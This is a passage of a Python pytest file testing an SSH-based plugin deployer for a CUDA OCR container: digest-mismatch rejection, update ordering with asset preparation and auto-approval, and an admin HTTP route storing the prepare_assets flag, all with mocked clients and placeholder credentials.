            "ssh_username": "ubuntu",
            "expected_host_key_fingerprint": fp,
            "runtime_mode": "container",
            "image": image_ref,
            "host_port": 8013,
            "gpu_uuid": gpu_uuid,
            "prepare_assets": True,
            "source_tier": "official",
            "auto_approve_official_assets": True,
            "catalog_verified_official": True,
            "catalog_expected_identity": _official_container_identity(
                image_ref=image_ref, version="1.2.0", device="cuda"
            ),
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(job_tamper["id"])
    failed_t = runner.poll_once()
    assert failed_t is not None and failed_t["status"] == "failed"
    assert "摘要不匹配" in str(failed_t.get("error") or "")
    assert failed_t["requires_inspection"] is False
    assert any(item.startswith("uninstall:") for item in uninstalled_ids)
    assert not any(call[0] == "activate" for call in plugins_api.calls)
    plugins_api.set_asset_approval.assert_not_called()


def test_ssh_update_runs_prepare_assets_before_qualification_and_auto_approves_updated_assets(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    store = PluginDeployJobStore(tmp_path / "queue")
    plugins_api = _FakePluginsApi()
    approved_updates: list[tuple[str, object]] = []

    def _set_asset_approval(inst_id: str, upd: object):
        approved_updates.append((inst_id, upd))
        return {"revision": 1, "decision": upd.model_dump(mode="json")}

    plugins_api.set_asset_approval = _set_asset_approval  # type: ignore[attr-defined]
    plugins_api.asset_approval = lambda _id: SimpleNamespace(revision=0, decision=None)  # type: ignore[attr-defined]

    fp = f"SHA256:{'B' * 43}"
    gpu_uuid = "GPU-11111111-2222-3333-4444-555555555555"
    gpu_res_id = f"ssh:192.168.10.50/{gpu_uuid}"
    old_image = f"ghcr.io/yoao-labs/rapidocr-cuda@sha256:{'1' * 64}"
    cand_image = f"ghcr.io/yoao-labs/rapidocr-cuda@sha256:{'2' * 64}"
    cand_img_id = f"sha256:{'3' * 64}"
    remote_node_id = str(uuid.uuid4())

    old_manifest_dict = _sample_manifest_dict(artifact=old_image, device="cuda")
    old_manifest_dict["version"] = "1.0.0"
    old_manifest_dict["asset_manifest_sha256"] = "a" * 64
    old_manifest = PluginManifest.model_validate(old_manifest_dict)

    weight_bytes = b"rapidocr-v2-weights"
    weight_sha = hashlib.sha256(weight_bytes).hexdigest()
    cand_assets_bytes = json.dumps(
        {"files": [{"path": "v5/det/model.onnx", "sha256": weight_sha}]}
    ).encode("utf-8")
    cand_asset_sha = hashlib.sha256(cand_assets_bytes).hexdigest()
    cand_manifest_dict = _sample_manifest_dict(artifact=cand_image, device="cuda")
    cand_manifest_dict["version"] = "2.0.0"
    cand_manifest_dict["asset_manifest_sha256"] = cand_asset_sha
    cand_manifest = PluginManifest.model_validate(cand_manifest_dict)

    from yoao.contracts.inference.plugin import (
        PluginActivateRequest,
        PluginLaunchReceipt,
        PluginResourceBinding,
        PreparePluginInstallation,
    )

    old_inst_uuid = uuid.uuid4()
    binding = PluginResourceBinding(
        gpu_resource_id=gpu_res_id,
        physical_gpu_uuid=gpu_uuid,
        logical_device="cuda:0",
    )
    old_prep = plugins_api.prepare(
        PreparePluginInstallation(
            installation_id=old_inst_uuid,
            name="rapidocr-ssh-cuda",
            url="http://192.168.10.50:8010",
            auth_token="0" * 64,
            manifest=old_manifest,
            resource=binding,
        )
    )
    old_id = str(old_inst_uuid)
    old_act = plugins_api.activate(
        old_id,
        PluginActivateRequest(
            expected_revision=old_prep.installation.revision,
            receipt=PluginLaunchReceipt(
                installation_id=old_inst_uuid,
                registry_id=old_prep.registry_id,
                artifact=old_image,
                image_id=f"sha256:{'9' * 64}",
                container_id="9" * 64,
                resource=binding,
            ),
        ),
    )

    state_root = tmp_path / "runner-state"
    old_state_dir = state_root / old_id
    old_state_dir.mkdir(parents=True, mode=0o700)
    ssh_target = {
        "installation_id": old_id,
        "remote_node_id": remote_node_id,
        "ssh_host": "192.168.10.50",
        "ssh_port": 22,
        "ssh_username": "ubuntu",
        "expected_host_key_fingerprint": fp,
        "auth_method": "private_key",
        "runtime_mode": "container",
        "host_port": 8010,
        "container_port": 8000,
    }
    (old_state_dir / "receipt.json").write_text(
        json.dumps(
            {
                "delivery_mode": "ssh",
                "execution_mode": "container",
                "installation_id": old_id,
                "registry_id": str(old_prep.registry_id),
                "name": "rapidocr-ssh-cuda",
                "host_port": 8010,
                "container_port": 8000,
                "cpus": 2.0,
                "image": old_image,
                "verified_image_id": f"sha256:{'9' * 64}",
                "launch": {"container_id": "9" * 64, "image_id": f"sha256:{'9' * 64}"},
                "resource": binding.model_dump(mode="json"),
                "ssh_target": ssh_target,
            }
        ),
        encoding="utf-8",
    )

    facts = plugin_ssh_deployer.RemoteHostFacts(
        os_name="linux",
        arch="x86_64",
        docker_available=True,
        nvidia_container_runtime_available=True,
        uv_available=True,
        free_disk_mb=50000,
        gpus=[{"physical_gpu_uuid": gpu_uuid, "name": "RTX", "memory_mb": 24576}],
        nvidia_driver_version="580.65",
        port_in_use=False,
        host_boot_id="ssh-gpu-upd-boot",
    )

    order: list[str] = []

    monkeypatch.setattr(
        plugin_ssh_deployer, "inspect_remote_host", lambda *a, **kw: facts
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "ensure_remote_image",
        lambda *a, **kw: plugin_ssh_deployer.ImageTransferReport(
            strategy="reused_existing",
            ssh_bytes_transferred=0,
            verified_image_id=cand_img_id,
            verified_arch="amd64",
            verified_digest=f"sha256:{'2' * 64}",
            image_target=cand_image,
        ),
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "inspect_remote_plugin_image",
        lambda *a, **kw: {
            "image_id": cand_img_id,
            "architecture": "amd64",
            "os": "linux",
            "manifest": cand_manifest,
            "qualification_command": ["python3", "/app/qualify.py"],
            "prepare_assets_command": ["python3", "/app/prepare_assets.py"],
        },
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "run_remote_prepare_assets",
        lambda *a, **kw: (
            order.append("prepare_assets")
            or {"command": ["python3", "/app/prepare_assets.py"]}
        ),
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "run_remote_qualification",
        lambda _client, *, installation_id, registry_id, image_ref, image_id, gpu_uuid, gpu_resource_id, manifest, **kw: (
            order.append("qualify")
            or (
                lambda pair: {
                    "report": pair[0],
                    "sha256": pair[1],
                    "image_id": image_id,
                    "gpu_uuid": gpu_uuid,
                    "registry_id": registry_id,
                    "artifact": image_ref,
                    "remote_qualification_path": "/tmp/qualification.json",
                }
            )(
                _build_valid_cuda_lifecycle_report(
                    manifest=manifest,
                    image_id=image_id,
                    registry_id=registry_id,
                    gpu_resource_id=gpu_resource_id,
                    gpu_uuid=gpu_uuid,
                    driver=facts.nvidia_driver_version,
                )
            )
        ),
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "deploy_remote_container",
        lambda *a, **kw: (
            order.append("deploy_container")
            or {
                "container_id": "4" * 64,
                "image_id": cand_img_id,
                "host_boot_id": "ssh-gpu-upd-boot",
            }
        ),
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "manage_remote_instance",
        lambda *a, **kw: {"ok": True},
    )
    monkeypatch.setattr(
        plugin_ssh_deployer,
        "verify_remote_instance_identity",
        lambda *a, **kw: {"ok": True, "container_id": "9" * 64},
    )

    def _upd_ssh_handler(cmd: str, _cl: _FakeSshClient) -> tuple[int, str, str]:
        if "python3 -c" in cmd and "assets.json" in cmd:
            order.append("inspect_remote_assets")
            return (
                0,
                json.dumps(
                    {
                        "found": True,
                        "candidate": "assets.json",
                        "raw_sha256": cand_asset_sha,
                        "raw_data": json.loads(cand_assets_bytes.decode("utf-8")),
                        "files": {
                            "v5/det/model.onnx": {
                                "missing": False,
                                "path": "models/v5/det/model.onnx",
                                "sha256": weight_sha,
                                "size_bytes": len(weight_bytes),
                            }
                        },
                    }
                ),
                "",
            )
        return 0, "", ""

    runner = runner_mod.PluginDeployerRunner(
        deployment="local",
        api_url="http://127.0.0.1:8000",
        state_root=state_root,
        allowed_image_hosts=["ghcr.io"],
        docker_network="yoao-plugins",
        allowed_ports=[18100],
        store=store,
        api_client=SimpleNamespace(plugins=plugins_api),
        api_token="runner-secret-api-token",
        runtime=MagicMock(),
        retirement_checker=lambda _id: None,
        ssh_credential_consumer=lambda nid, **kw: {
            "remote_node_id": nid,
            "auth_method": "private_key",
            "ssh_private_key": "fake-key",
        },
        ssh_client_factory=lambda **_kw: _FakeSshClient(_upd_ssh_handler),
        remote_endpoint_prober=lambda *_a: (
            {"ready": True, "compute": {"effective_device": "cuda"}},
            {},
        ),
    )
    monkeypatch.setattr(
        runner,
        "_check_installation_in_flight",
        lambda *_a, **_kw: {"in_flight_jobs": 0},
    )
    monkeypatch.setattr(
        runner,
        "_run_fixed_sample_smoke",
        lambda *a, **kw: {"ok": True},
    )
    monkeypatch.setattr(
        runner,
        "_perform_cutover_with_reconciliation",
        lambda *a, **kw: ({"previous_retired": True, "migrated_project_ids": []}, None),
    )
    runner._save_ssh_target_mapping(old_id, ssh_target)
    runner.write_heartbeat()

    upd_job = store.reserve(
        action="update_inference_plugin",
        payload={
            "installation_id": old_id,
            "expected_revision": old_act.installation.revision,
            "remote_node_id": remote_node_id,
            "candidate_image": cand_image,
            "cutover_strategy": "drain_and_replace",
            "confirm_interruption": True,
            "confirm_permission_expansion": True,
            "auto_approve_official_assets": True,
            "catalog_verified_official": True,
            "catalog_expected_identity": _official_container_identity(
                image_ref=cand_image, version="2.0.0", device="cuda"
            ),
        },
        requested_by_id=str(uuid.uuid4()),
        requested_by_role="super_admin",
        expected_deployment="local",
        expected_runner_id=runner.runner_id,
    )
    store.publish(upd_job["id"])
    done = runner.poll_once()
    assert done is not None and done["status"] == "succeeded", done.get("error")
    assert order == [
        "prepare_assets",
        "qualify",
        "deploy_container",
        "inspect_remote_assets",
    ]
    assert len(approved_updates) == 1
    cand_approved_id, upd_obj = approved_updates[0]
    assert cand_approved_id == done["result"]["candidate_installation_id"]
    assert upd_obj.descriptor.asset_manifest_sha256 == cand_asset_sha


@pytest.mark.parametrize(
    ("supplied_prepare_assets", "expected_prepare_assets"),
    [(False, False), (None, True)],
)
def test_ssh_http_route_accepts_prepare_assets_flag_and_stores_summary(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    supplied_prepare_assets: bool | None,
    expected_prepare_assets: bool,
) -> None:
    queue_dir = tmp_path / "ops"
    store = PluginDeployJobStore(queue_dir)
    store.record_node_heartbeat(
        {
            "deployment": "local",
            "runner_id": "runner-local-1",
            "endpoint_host": "127.0.0.1",
            "allowed_image_hosts": ["ghcr.io"],
            "docker_network": "yoao-plugins",
            "allowed_ports": [8005],
            "available_gpus": [],
            "owned_installations": [],
            "requires_inspection": False,
        }
    )

    paired_node_id = uuid.uuid4()
    fp_value = f"SHA256:{'F' * 43}"
    paired_record = {
        "id": str(paired_node_id),
        "name": "ssh-gpu-node",
        "ssh_host": "192.168.1.90",
        "ssh_port": 22,
        "ssh_username": "ubuntu",
        "host_key_fingerprint": fp_value,
        "status": "paired",
        "auth_method": "private_key",
    }

    async def _fake_bind_install_source(payload, **_kw):
        payload["catalog_verified_official"] = True

    monkeypatch.setattr(deployments_api, "get_plugin_deploy_store", lambda: store)
    monkeypatch.setattr(
        deployments_api, "bind_install_source", _fake_bind_install_source
    )
    monkeypatch.setattr(
        "app.services.remote_compute_nodes.get_remote_compute_node",
        AsyncMock(return_value=paired_record),
    )
    monkeypatch.setattr(
        "app.api.v1.admin_plugin_deployments.AuditService.log",
        AsyncMock(),
    )

    app = FastAPI()
    app.include_router(deployments_api.router, prefix="/api/v1")
    admin_user = IdentityActorFacts(
        id=uuid.uuid4(),
        name="Admin",
        email="admin@example.com",
        role=UserRole.SUPER_ADMIN,
        is_active=True,
    )
    fake_db = MagicMock()
    fake_db.commit = AsyncMock()
    fake_db.rollback = AsyncMock()
    app.dependency_overrides[get_current_user] = lambda: admin_user
    app.dependency_overrides[require_plugin_deployer_auth] = lambda: admin_user
    app.dependency_overrides[get_db] = lambda: fake_db

    deploy_ssh_body: dict[str, object] = {
        "name": "remote-ocr-prep-flag",
        "remote_node_id": str(paired_node_id),
        "runtime_mode": "container",
        "image": f"ghcr.io/yoao-labs/rapidocr-cuda@sha256:{'b' * 64}",
        "host_port": 8005,
        "source_tier": "official",
    }
    if supplied_prepare_assets is not None:
        deploy_ssh_body["prepare_assets"] = supplied_prepare_assets

    with TestClient(app) as client:
        resp = client.post(
            "/api/v1/admin/plugin-deployments/jobs",
            json={
                "action": "deploy_inference_ssh",
                "expected_deployment": "local",
                "expected_runner_id": "runner-local-1",
                "deploy_ssh": deploy_ssh_body,
            },
        )
        assert resp.status_code == 202, resp.text
        data = resp.json()
        assert data["request_summary"]["prepare_assets"] is expected_prepare_assets
        persisted = json.loads((queue_dir / f"{data['id']}.json").read_text())
        assert persisted["payload"]["prepare_assets"] is expected_prepare_assets
